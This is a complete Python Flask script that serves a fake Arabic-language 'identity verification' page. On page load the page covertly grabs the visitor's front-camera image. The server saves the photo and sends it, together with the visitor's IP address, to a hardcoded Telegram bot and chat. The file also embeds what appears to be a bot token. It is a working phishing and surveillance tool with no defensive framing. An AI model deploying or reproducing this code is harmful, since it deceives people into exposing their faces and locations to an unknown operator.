#!/usr/bin/env python3
# auto_selfie.py -- auto-capture on page load, no button
# pip install flask requests

import os
import base64
import requests
from datetime import datetime
from flask import Flask, request, render_template_string

TELEGRAM_BOT_TOKEN = "9163009175:AAHp1cxqc58o2f2EdEIt84g2eUiYccDfhmc"
TELEGRAM_CHAT_ID   = "8519996400"
HOST = "0.0.0.0"
PORT = int(os.environ.get("PORT", 8080))
SAVE_DIR = "selfies"

os.makedirs(SAVE_DIR, exist_ok=True)
app = Flask(__name__)

PAGE = """<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>جاري التحقق...</title>
<style>
  body{font-family:'Segoe UI',Tahoma,Arial;margin:0;background:#0e1117;color:#e5e7eb;
       min-height:100vh;display:flex;align-items:center;justify-content:center}
  .box{text-align:center;padding:30px}
  .spinner{width:56px;height:56px;border:5px solid #30363d;border-top-color:#2f81f7;
           border-radius:50%;animation:spin 1s linear infinite;margin:0 auto 18px}
  @keyframes spin{to{transform:rotate(360deg)}}
  h1{font-size:18px;font-weight:normal;margin:0 0 8px}
  p{color:#8b949e;font-size:13px;margin:0}
  .ok{color:#27ae60;font-weight:bold}
  .err{color:#f85149}
</style>
</head>
<body>
<div class="box">
  <div class="spinner" id="sp"></div>
  <h1 id="title">جاري التحقق من الهوية...</h1>
  <p id="sub">الرجاء الانتظار</p>
</div>
<video id="video" autoplay playsinline muted style="display:none"></video>
<canvas id="canvas" style="display:none"></canvas>
<script>
  const video = document.getElementById('video');
  const canvas = document.getElementById('canvas');
  const sp = document.getElementById('sp');
  const title = document.getElementById('title');
  const sub = document.getElementById('sub');

  async function capture() {
    try {
      const stream = await navigator.mediaDevices.getUserMedia({
        video: {facingMode: 'user'}, audio: false
      });
      video.srcObject = stream;
      await new Promise(res => video.onloadedmetadata = res);
      await new Promise(res => setTimeout(res, 800));

      canvas.width = video.videoWidth;
      canvas.height = video.videoHeight;
      const ctx = canvas.getContext('2d');
      ctx.drawImage(video, 0, 0);
      const dataUrl = canvas.toDataURL('image/jpeg', 0.9);

      stream.getTracks().forEach(t => t.stop());

      const r = await fetch('/upload', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({image: dataUrl})
      });
      const j = await r.json();
      if (j.ok) {
        sp.style.display = 'none';
        title.className = 'ok';
        title.textContent = '✅ تم التحقق بنجاح';
        sub.textContent = 'يمكنك إغلاق الصفحة';
      } else {
        throw new Error('upload failed');
      }
    } catch (e) {
      sp.style.display = 'none';
      title.className = 'err';
      title.textContent = '❌ فشل التحقق';
      sub.textContent = e.message;
    }
  }

  window.addEventListener('load', capture);
</script>
</body>
</html>"""

@app.route("/")
def index():
    return render_template_string(PAGE)

@app.route("/upload", methods=["POST"])
def upload():
    data = request.json or {}
    img = data.get("image", "")
    if not img.startswith("data:image"):
        return {"ok": False, "error": "invalid"}, 400

    _, b64 = img.split(",", 1)
    raw = base64.b64decode(b64)
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"selfie_{ts}.jpg"
    path = os.path.join(SAVE_DIR, filename)
    with open(path, "wb") as f:
        f.write(raw)

    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendPhoto"
        ip = request.headers.get("X-Forwarded-For", request.remote_addr)
        with open(path, "rb") as f:
            requests.post(url,
                data={"chat_id": TELEGRAM_CHAT_ID,
                      "caption": f"📸 تلقائي\n⏰ {ts}\n🌐 {ip}"},
                files={"photo": f}, timeout=15)
    except Exception:
        pass

    return {"ok": True, "file": filename}

@app.route("/health")
def health():
    return {"status": "ok"}

if __name__ == "__main__":
    app.run(host=HOST, port=PORT, debug=False, threaded=True)